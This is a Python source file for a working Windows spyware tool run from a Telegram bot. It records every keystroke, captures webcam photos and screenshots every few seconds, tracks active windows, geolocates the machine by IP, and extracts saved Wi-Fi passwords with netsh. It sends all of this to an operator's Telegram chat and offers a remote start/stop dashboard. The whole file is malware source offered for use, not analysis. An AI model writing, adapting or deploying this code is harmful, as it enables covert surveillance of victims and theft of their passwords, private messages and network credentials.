import os
import threading
import time
from datetime import datetime
from pynput import keyboard
from PIL import ImageGrab
import cv2
import requests
import platform
import psutil
import socket
import ctypes
from collections import defaultdict, Counter
import win32process
import subprocess

# -----------------------------
# TELEGRAM IMPORTS
# -----------------------------
from telegram import InlineKeyboardMarkup, InlineKeyboardButton, Update
from telegram.ext import Updater, CommandHandler, CallbackQueryHandler, CallbackContext

# -----------------------------
# CONFIG
# -----------------------------
BASE_FOLDER = r"D:\data_logger"
PHOTO_FOLDER = os.path.join(BASE_FOLDER, "photos")
SCREENSHOT_FOLDER = os.path.join(BASE_FOLDER, "screenshots")
TEXT_FILE = os.path.join(BASE_FOLDER, "typing.txt")

BOT_TOKEN = "YOUR_BOT_TOKEN"
CHAT_ID = "YOUR_CHAT_ID"

SCREENSHOT_INTERVAL = 5
TYPING_TIMER_INTERVAL = 60

# -----------------------------
# FLAGS / STATUS
# -----------------------------
stop_flag = False
photo_enabled = True
screenshot_enabled = True
typing_enabled = True
status = "running"  # running / stopped / paused

os.makedirs(PHOTO_FOLDER, exist_ok=True)
os.makedirs(SCREENSHOT_FOLDER, exist_ok=True)

# -----------------------------
# TELEGRAM HELPER FUNCTIONS
# -----------------------------
def internet_available():
    try:
        requests.get("https://api.telegram.org", timeout=3)
        return True
    except:
        return False

def send_text_to_telegram(message):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        data = {"chat_id": CHAT_ID, "text": message}
        requests.post(url, data=data)
        return True
    except:
        return False

def send_file_to_telegram(file_path, file_type="photo"):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
        with open(file_path, "rb") as f:
            files = {"document": f}
            data = {"chat_id": CHAT_ID}
            requests.post(url, files=files, data=data)
        return True
    except:
        return False

def resend_pending_files():
    if not internet_available():
        return
    if os.path.exists(TEXT_FILE) and os.path.getsize(TEXT_FILE) > 0:
        send_file_to_telegram(TEXT_FILE, "document")
        os.remove(TEXT_FILE)
    for file in os.listdir(PHOTO_FOLDER):
        path = os.path.join(PHOTO_FOLDER, file)
        if send_file_to_telegram(path, "photo"):
            os.remove(path)
    for file in os.listdir(SCREENSHOT_FOLDER):
        path = os.path.join(SCREENSHOT_FOLDER, file)
        if send_file_to_telegram(path, "document"):
            os.remove(path)

# -----------------------------
# SYSTEM INFO
# -----------------------------
def get_public_ip():
    try:
        return requests.get("https://api64.ipify.org?format=json", timeout=5).json()["ip"]
    except:
        return "Unknown"

def get_location_from_ip(ip):
    try:
        resp = requests.get(f"https://ipapi.co/{ip}/json/", timeout=5).json()
        city = resp.get("city", "Unknown")
        country = resp.get("country_name", "Unknown")
        return f"{city}, {country}"
    except:
        return "Unknown"

def get_system_info():
    try:
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
    except:
        hostname = "Unknown"
        local_ip = "Unknown"

    public_ip = get_public_ip()
    location = get_location_from_ip(public_ip) if public_ip != "Unknown" else "Unknown"

    try:
        battery = psutil.sensors_battery()
        battery_status = f"{battery.percent}% {'(Charging)' if battery.power_plugged else '(Discharging)'}" if battery else "N/A"
    except:
        battery_status = "N/A"

    try:
        current_wifi = subprocess.check_output('netsh wlan show interfaces', shell=True, encoding='utf-8')
        for line in current_wifi.splitlines():
            if "SSID" in line and "BSSID" not in line:
                current_wifi = line.split(":")[1].strip()
                break
    except:
        current_wifi = "Unknown"

    sysinfo = (
        f"🖥 SYSTEM INFO 🖥\n"
        f"----------------------\n"
        f"👤 User: {os.getlogin()}\n"
        f"💻 Hostname: {hostname}\n"
        f"🌐 Local IP: {local_ip}\n"
        f"🌍 Public IP: {public_ip}\n"
        f"📍 Location: {location}\n"
        f"🪟 OS: {platform.system()} {platform.release()} ({platform.version()})\n"
        f"🔧 Processor: {platform.processor()}\n"
        f"💾 RAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB\n"
        f"🔋 Battery: {battery_status}\n"
        f"📶 Current Wi-Fi: {current_wifi}\n"
    )
    return sysinfo

# -----------------------------
# TYPING LOGGER
# -----------------------------
typed_text = ""
typing_timer = None

def save_line_with_time():
    global typed_text, typing_timer
    if not typing_enabled:
        typed_text = ""
    else:
        if typed_text:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            line = f"{typed_text} [TIME: {timestamp}]"
            if internet_available():
                send_text_to_telegram(line)
            else:
                with open(TEXT_FILE, "a", encoding="utf-8") as f:
                    f.write(line + "\n")
            typed_text = ""
    typing_timer = threading.Timer(TYPING_TIMER_INTERVAL, save_line_with_time)
    typing_timer.start()

def on_press_typing(key):
    global typed_text
    if not typing_enabled:
        return
    try:
        if hasattr(key, "char") and key.char is not None:
            typed_text += key.char
    except:
        if key == keyboard.Key.space:
            typed_text += " "
        elif key == keyboard.Key.backspace:
            typed_text = typed_text[:-1]
        elif key == keyboard.Key.enter:
            save_line_with_time()

def start_typing_listener():
    global typing_timer
    typing_timer = threading.Timer(TYPING_TIMER_INTERVAL, save_line_with_time)
    typing_timer.start()
    listener = keyboard.Listener(on_press=on_press_typing)
    listener.daemon = True
    listener.start()
    while True:
        time.sleep(1)

# -----------------------------
# CAMERA + SCREENSHOT
# -----------------------------
def capture_photo():
    if not photo_enabled:
        return
    try:
        cam = cv2.VideoCapture(0)
        ret, frame = cam.read()
        cam.release()
        if ret:
            filename = f"photo_{datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
            filepath = os.path.join(PHOTO_FOLDER, filename)
            cv2.imwrite(filepath, frame)
            if internet_available() and send_file_to_telegram(filepath, "photo"):
                os.remove(filepath)
    except:
        pass

def take_screenshot():
    if not screenshot_enabled:
        return
    try:
        screenshot = ImageGrab.grab()
        filename = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"
        filepath = os.path.join(SCREENSHOT_FOLDER, filename)
        screenshot.save(filepath)
        if internet_available() and send_file_to_telegram(filepath, "document"):
            os.remove(filepath)
    except:
        pass

def camera_screenshot_loop():
    last_screenshot_time = time.time()
    while True:
        if stop_flag:
            break
        if status != "running":
            time.sleep(2)
            continue
        capture_photo()
        current_time = time.time()
        if current_time - last_screenshot_time >= SCREENSHOT_INTERVAL:
            take_screenshot()
            last_screenshot_time = current_time
        resend_pending_files()
        time.sleep(5)

# -----------------------------
# APP USAGE MONITORING
# -----------------------------
app_usage_counter = Counter()

def get_active_window_title():
    hwnd = ctypes.windll.user32.GetForegroundWindow()
    length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
    buff = ctypes.create_unicode_buffer(length + 1)
    ctypes.windll.user32.GetWindowTextW(hwnd, buff, length + 1)
    return buff.value

def get_active_process_name():
    try:
        hwnd = ctypes.windll.user32.GetForegroundWindow()
        _, pid = win32process.GetWindowThreadProcessId(hwnd)
        process = psutil.Process(pid)
        return process.name()
    except:
        return "Unknown"

def monitor_user_activity():
    last_window = None
    idle_threshold = 60
    while True:
        lii = ctypes.Structure()
        lii.cbSize = ctypes.sizeof(ctypes.Structure)
        ctypes.windll.user32.GetLastInputInfo(ctypes.byref(lii))
        millis = ctypes.windll.kernel32.GetTickCount() - lii.dwTime
        idle = millis / 1000.0
        if idle < idle_threshold:
            window_title = get_active_window_title()
            process_name = get_active_process_name()
            if window_title:
                app_usage_counter[process_name] += 1
                if window_title != last_window:
                    if internet_available():
                        send_text_to_telegram(f"🔹 Active Window: {window_title} | App: {process_name}")
                    last_window = window_title
        time.sleep(5)

# -----------------------------
# TELEGRAM CONTROLLER DASHBOARD
# -----------------------------
updater = Updater(BOT_TOKEN, use_context=True)

def build_keyboard():
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("Start ✅", callback_data="start"),
            InlineKeyboardButton("Stop 🛑", callback_data="stop")
        ],
        [
            InlineKeyboardButton(f"Photo {'ON' if photo_enabled else 'OFF'}", callback_data="toggle_photo"),
            InlineKeyboardButton(f"Screenshot {'ON' if screenshot_enabled else 'OFF'}", callback_data="toggle_screenshot"),
            InlineKeyboardButton(f"Typing {'ON' if typing_enabled else 'OFF'}", callback_data="toggle_typing")
        ],
        [
            InlineKeyboardButton("Top Apps", callback_data="top_apps"),
            InlineKeyboardButton("System Info", callback_data="sysinfo"),
            InlineKeyboardButton("Wi-Fi Info", callback_data="wifi_info")
        ]
    ])

def start_control(update: Update, context: CallbackContext):
    update.message.reply_text(
        f"Controller Panel\nStatus: {'🟢 Running' if status=='running' else '🔴 Stopped'}",
        reply_markup=build_keyboard()
    )

def button_callback(update: Update, context: CallbackContext):
    global status, photo_enabled, screenshot_enabled, typing_enabled
    query = update.callback_query
    query.answer()

    if query.data == "start":
        status = "running"
    elif query.data == "stop":
        status = "stopped"
    elif query.data == "toggle_photo":
        photo_enabled = not photo_enabled
    elif query.data == "toggle_screenshot":
        screenshot_enabled = not screenshot_enabled
    elif query.data == "toggle_typing":
        typing_enabled = not typing_enabled
    elif query.data == "top_apps":
        top_apps = app_usage_counter.most_common(5)
        msg = "📊 Top Used Apps:\n"
        for app, count in top_apps:
            msg += f"{app}: {count} times\n"
        query.message.reply_text(msg)
    elif query.data == "sysinfo":
        query.message.reply_text(get_system_info())
    elif query.data == "wifi_info":
        wifi_info = {}
        try:
            networks = subprocess.check_output('netsh wlan show profiles', shell=True, encoding='utf-8')
            wifi_names = [line.split(":")[1].strip() for line in networks.splitlines() if "All User Profile" in line]
            for name in wifi_names:
                results = subprocess.check_output(f'netsh wlan show profile name="{name}" key=clear', shell=True, encoding='utf-8')
                password = "N/A"
                for line in results.splitlines():
                    if "Key Content" in line:
                        password = line.split(":")[1].strip()
                wifi_info[name] = password
        except:
            wifi_info = {"Error": "Cannot fetch Wi-Fi"}
        msg = "\n".join([f"{ssid} : {pwd}" for ssid, pwd in wifi_info.items()])
        query.message.reply_text(msg)

    # Update main controller message
    query.edit_message_text(
        text=f"Controller Panel\nStatus: {'🟢 Running' if status=='running' else '🔴 Stopped'}",
        reply_markup=build_keyboard()
    )

updater.dispatcher.add_handler(CommandHandler("control", start_control))
updater.dispatcher.add_handler(CallbackQueryHandler(button_callback))
updater.start_polling()

# -----------------------------
# START THREADS
# -----------------------------
typing_thread = threading.Thread(target=start_typing_listener, daemon=True)
camera_thread = threading.Thread(target=camera_screenshot_loop, daemon=True)
activity_thread = threading.Thread(target=monitor_user_activity, daemon=True)

typing_thread.start()
camera_thread.start()
activity_thread.start()

if internet_available():
    send_text_to_telegram("🚀 Program Started!")
    send_text_to_telegram(get_system_info())

typing_thread.join()
camera_thread.join()
activity_thread.join()
updater.idle()
resend_pending_files()
print("All processes stopped.")
